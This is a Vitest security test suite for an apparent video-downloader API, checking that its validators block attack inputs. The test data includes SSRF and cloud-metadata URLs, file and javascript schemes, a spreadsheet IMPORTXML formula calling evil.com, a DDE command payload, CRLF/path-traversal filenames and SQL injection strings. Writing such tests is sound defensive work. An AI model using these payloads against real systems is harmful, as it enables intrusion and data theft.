import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { POST as extractPost } from "@/app/api/v1/extract/route";
import { POST as feedbackPost } from "@/app/api/v1/feedback/route";
import {
  DELETE as pendingLogsDelete,
  GET as pendingLogsGet,
} from "@/app/api/v1/internal/pending-logs/route";
import { AckLogsSchema, FeedbackRequestSchema } from "@/lib/db/schemas";
import {
  readJsonWithSizeLimit,
  sanitizeDownloadFilename,
  sanitizeForSpreadsheet,
} from "@/lib/security/http-security";
import {
  resetInternalSyncRateLimiter,
  verifyBearerToken,
} from "@/lib/security/sync-auth";
import { validateMediaUrl } from "@/lib/security/url-validator";

const STRONG_KEY = "strong-production-sync-key-1234567890";

describe("Security Hardening Suite (Red Team Simulations)", () => {
  const originalSyncKey = process.env.SYNC_API_KEY;
  const originalDbUrl = process.env.DATABASE_URL;

  beforeEach(() => {
    process.env.SYNC_API_KEY = STRONG_KEY;
    delete process.env.DATABASE_URL;
    resetInternalSyncRateLimiter();
  });

  afterEach(() => {
    if (originalSyncKey === undefined) {
      delete process.env.SYNC_API_KEY;
    } else {
      process.env.SYNC_API_KEY = originalSyncKey;
    }
    if (originalDbUrl === undefined) {
      delete process.env.DATABASE_URL;
    } else {
      process.env.DATABASE_URL = originalDbUrl;
    }
  });

  it("blocks SSRF, cloud metadata, credential bypass, fake subdomains, and unsafe schemes", () => {
    const attackUrls = [
      "http://127.0.0.1",
      "http://127.0.0.1:8080/admin",
      "http://169.254.169.254/latest/meta-data/",
      "https://youtube.com@evil.com/watch?v=123",
      "https://youtube.com.evil.com/watch?v=123",
      "javascript:alert(1)",
      "file:///etc/passwd",
      "data:text/html,<script>alert(1)</script>",
      "ftp://youtube.com/file.mp4",
      "gopher://127.0.0.1:6379/_INFO",
    ];

    for (const payload of attackUrls) {
      expect(() => validateMediaUrl(payload), `Should block: ${payload}`).toThrow();
    }
  });

  it("neutralizes Google Sheets Formula Injection (CWE-1236) without touching safe URLs", () => {
    const formulaPayloads = [
      '=IMPORTXML("http://evil.com","//a")',
      "+cmd|' /C calc'!A0",
      "-2+3",
      "@SUM(1+1)",
      "\t=1+1",
      "\r=1+1",
    ];

    for (const payload of formulaPayloads) {
      expect(sanitizeForSpreadsheet(payload).startsWith("'")).toBe(true);
    }

    expect(
      sanitizeForSpreadsheet("https://www.tiktok.com/@user/video/123")
    ).toBe("https://www.tiktok.com/@user/video/123");
    expect(sanitizeForSpreadsheet("Video Bagus Banget")).toBe(
      "Video Bagus Banget"
    );
  });

  it("sanitizes filenames against CRLF header injection and path traversal", () => {
    const dirty = '../../etc/passwd\r\nSet-Cookie: hacked=1"';
    const clean = sanitizeDownloadFilename(dirty);
    expect(clean).not.toContain("\r");
    expect(clean).not.toContain("\n");
    expect(clean).not.toContain('"');
    expect(clean).not.toContain("..");
    expect(clean).not.toContain("/");
  });

  it("rejects SQL injection payloads and non-array IDs via strict Zod schemas", () => {
    expect(
      AckLogsSchema.safeParse({ ids: "' OR '1'='1" }).success
    ).toBe(false);
    expect(
      AckLogsSchema.safeParse({ ids: '"; DROP TABLE download_logs; --' }).success
    ).toBe(false);
    expect(
      AckLogsSchema.safeParse({ ids: [1, 2], extraField: "hack" }).success
    ).toBe(false);
    expect(
      AckLogsSchema.safeParse({ ids: Array.from({ length: 201 }, (_, i) => i + 1) })
        .success
    ).toBe(false);
    expect(
      FeedbackRequestSchema.safeParse({
        message: "Pesan valid aman",
        isAdmin: true,
      }).success
    ).toBe(false);
  });

  it("fails closed on empty, short, malformed, or wrong Bearer tokens", () => {
    expect(verifyBearerToken(`Bearer ${STRONG_KEY}`, "")).toBe(false);
    expect(verifyBearerToken(`Bearer ${STRONG_KEY}`, undefined)).toBe(false);
    expect(verifyBearerToken("Bearer short", "short")).toBe(false);
    expect(verifyBearerToken(`Basic ${STRONG_KEY}`, STRONG_KEY)).toBe(false);
    expect(verifyBearerToken(null, STRONG_KEY)).toBe(false);
    expect(verifyBearerToken("Bearer wrong-token-123456789", STRONG_KEY)).toBe(
      false
    );
    expect(verifyBearerToken(`Bearer ${STRONG_KEY}`, STRONG_KEY)).toBe(true);
  });

  it("rejects oversized JSON bodies (>8 KB) with HTTP 413", async () => {
    const hugeBody = JSON.stringify({
      url: "https://www.tiktok.com/@u/video/1",
      website: "a".repeat(12_000),
    });

    const directResult = await readJsonWithSizeLimit(
      new Request("https://downloader.example.com/api/v1/extract", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: hugeBody,
      })
    );
    expect(directResult.ok).toBe(false);
    if (!directResult.ok) {
      expect(directResult.status).toBe(413);
    }

    const extractRes = await extractPost(
      new Request("https://downloader.example.com/api/v1/extract", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-vercel-forwarded-for": "198.51.100.77",
        },
        body: hugeBody,
      })
    );
    expect(extractRes.status).toBe(413);

    const feedbackRes = await feedbackPost(
      new Request("https://downloader.example.com/api/v1/feedback", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-vercel-forwarded-for": "198.51.100.78",
        },
        body: hugeBody,
      })
    );
    expect(feedbackRes.status).toBe(413);
  });

  it("rate limits brute-force bursts on internal endpoints with HTTP 429", async () => {
    const ip = "203.0.113.200";
    let saw429 = false;
    for (let i = 0; i < 35; i++) {
      const res = await pendingLogsGet(
        new Request(
          "https://downloader.example.com/api/v1/internal/pending-logs",
          {
            headers: {
              "x-vercel-forwarded-for": ip,
              Authorization: `Bearer wrong-attempt-${i}`,
            },
          }
        )
      );
      if (res.status === 429) {
        saw429 = true;
        expect(res.headers.get("Cache-Control")).toContain("no-store");
        break;
      }
    }
    expect(saw429).toBe(true);
  });

  it("rejects mass-assignment fields on DELETE /api/v1/internal/pending-logs", async () => {
    const res = await pendingLogsDelete(
      new Request(
        "https://downloader.example.com/api/v1/internal/pending-logs",
        {
          method: "DELETE",
          headers: {
            "Content-Type": "application/json",
            "x-vercel-forwarded-for": "203.0.113.201",
            Authorization: `Bearer ${STRONG_KEY}`,
          },
          body: JSON.stringify({ ids: [1], unexpected: true }),
        }
      )
    );
    expect(res.status).toBe(400);
  });
});

